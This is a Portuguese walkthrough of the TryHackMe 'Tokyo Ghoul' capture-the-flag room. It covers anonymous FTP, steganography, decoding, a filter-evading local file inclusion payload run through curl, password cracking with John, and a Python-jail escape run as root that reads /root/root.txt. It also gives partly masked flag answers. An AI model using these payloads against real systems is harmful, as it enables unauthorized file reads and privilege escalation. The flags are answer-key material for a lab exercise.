# Tokyo Ghoul

- Sala: [TryHackMe — Tokyo Ghoul](https://tryhackme.com/room/tokyoghoul666)
- Categoria: exploração web e sistemas
- Técnicas: FTP anônimo, análise de binário, steghide, Morse, LFI, John e escape de Python.

## Tarefa 1, pergunta 1 - Leitura

Leia a descrição da sala e identifique que os arquivos de Rize e as pistas estão distribuídos entre a aplicação web e o FTP.

Resposta: sem entrada; clique em **Check**.

## Tarefa 1, pergunta 2 - Máquina

Inicie somente a Lab Machine, conecte a Kali local pela VPN e aguarde o IP.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 1 - Varredura Nmap

Execute `nmap -sC -sV -p- <IP>` e guarde o resultado para as duas perguntas seguintes.

Resposta: sem entrada; clique em **Check**.

## Tarefa 2, pergunta 2 - Portas abertas

Conte as linhas em estado `open` no Nmap, sem incluir portas fechadas ou filtradas.

Resposta: `...`

## Tarefa 2, pergunta 3 - Sistema operacional

Leia o sistema indicado pela detecção de serviço do SSH e confirme-o depois do login com `cat /etc/os-release`.

Resposta: `Ubu...`

## Tarefa 3, pergunta 1 - Página com a nota

Siga o link da página inicial e inspecione o HTML da sala de Jason. O nome do arquivo da página que contém o comentário sobre o FTP é o valor pedido.

Resposta: `jas...`

## Tarefa 3, pergunta 2 - Chave do executável Rize

Entre no FTP como `anonymous` e baixe `need_to_talk` e `rize_and_kaneki.jpg`. Execute `strings need_to_talk` e confira a palavra exigida pelo binário antes de informá-la ao programa.

Resposta: `kam...`

## Tarefa 3, pergunta 3 - Obter a outra nota

Execute `need_to_talk` com a chave descoberta, anote a senha que ele mostra e use `steghide extract -sf rize_and_kaneki.jpg` para recuperar o texto escondido. Após ler a nota, marque a etapa.

Resposta: sem entrada; clique em **Check**.

## Tarefa 4, pergunta 1 - Significado da mensagem

Decodifique o texto da imagem em três camadas: Morse, hexadecimal e Base64, nessa ordem. Verifique que cada saída tem o formato esperado pela camada seguinte. O texto final nomeia um diretório do site.

Resposta: `d1r...`

## Tarefa 4, pergunta 2 - Procurar fraqueza

Enumere o diretório obtido na mensagem e abra a aplicação `claim`. Identifique o parâmetro `view`, que escolhe um arquivo para mostrar, e marque a etapa de descoberta.

Resposta: sem entrada; clique em **Check**.

## Tarefa 4, pergunta 3 - Quebrar o achado

Teste `view` em `/claim/index.php` com um caminho local como `/etc/passwd`. A forma literal pode ser filtrada. Codifique **barras e pontos** da travessia; `quote` sozinho preserva o ponto por ser caractere não reservado, por isso a substituição adicional. Ajuste a quantidade de diretórios `../` até o corpo da resposta exibir as linhas do arquivo:

```bash
PAYLOAD=$(python3 - <<'PY'
from urllib.parse import quote
print(quote('/../../../../etc/passwd', safe='').replace('.', '%2E'))
PY
)
curl -s "http://<IP>/<DIRETORIO_DECODIFICADO>/claim/index.php?view=$PAYLOAD"
```

Depois de confirmar a leitura, marque a etapa.

Resposta: sem entrada; clique em **Check**.

## Tarefa 4, pergunta 4 - Usuário de Rize

Na saída de `/etc/passwd` obtida pela inclusão local, procure o registro relacionado a Rize. Separe o nome de login antes do primeiro `:`; guarde o campo de hash do mesmo registro para a próxima pergunta.

Resposta: `kam...`

## Tarefa 4, pergunta 5 - Senha de Rize

Salve a linha do usuário ou somente o hash associado em um arquivo local e teste-o com `john --wordlist=/usr/share/wordlists/rockyou.txt <ARQUIVO_DE_HASH>`. Confirme a senha com `john --show <ARQUIVO_DE_HASH>` antes de abrir o SSH.

Resposta: `pas...`

## Tarefa 5, pergunta 1 - user.txt

Entre por SSH com o usuário e a senha recuperados, confirme `id` e leia `~/user.txt`.

Resposta: `e62...`

## Tarefa 5, pergunta 2 - root.txt

Execute `sudo -l` e leia `jail.py`, permitido como root. A filtragem bloqueia palavras por substring e depois executa a entrada com `exec`. Execute o script com o **comando exato** mostrado pelo sudoers. No prompt do programa, construa os nomes proibidos por concatenação para que o filtro textual não os veja:

```python
getattr(getattr(__builtins__, '__imp'+'ort__')('o'+'s'), 'sys'+'tem')('cat /root/root.txt')
```

O `getattr` obtém o importador e a função de comando só em tempo de execução. Confira a saída antes de responder.

Resposta: `9d7...`

## Tarefa 6, pergunta 1 - Agradecimento

Depois de conferir as flags, encerre a Lab Machine e marque a tarefa final.

Resposta: sem entrada; clique em **Check**.

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
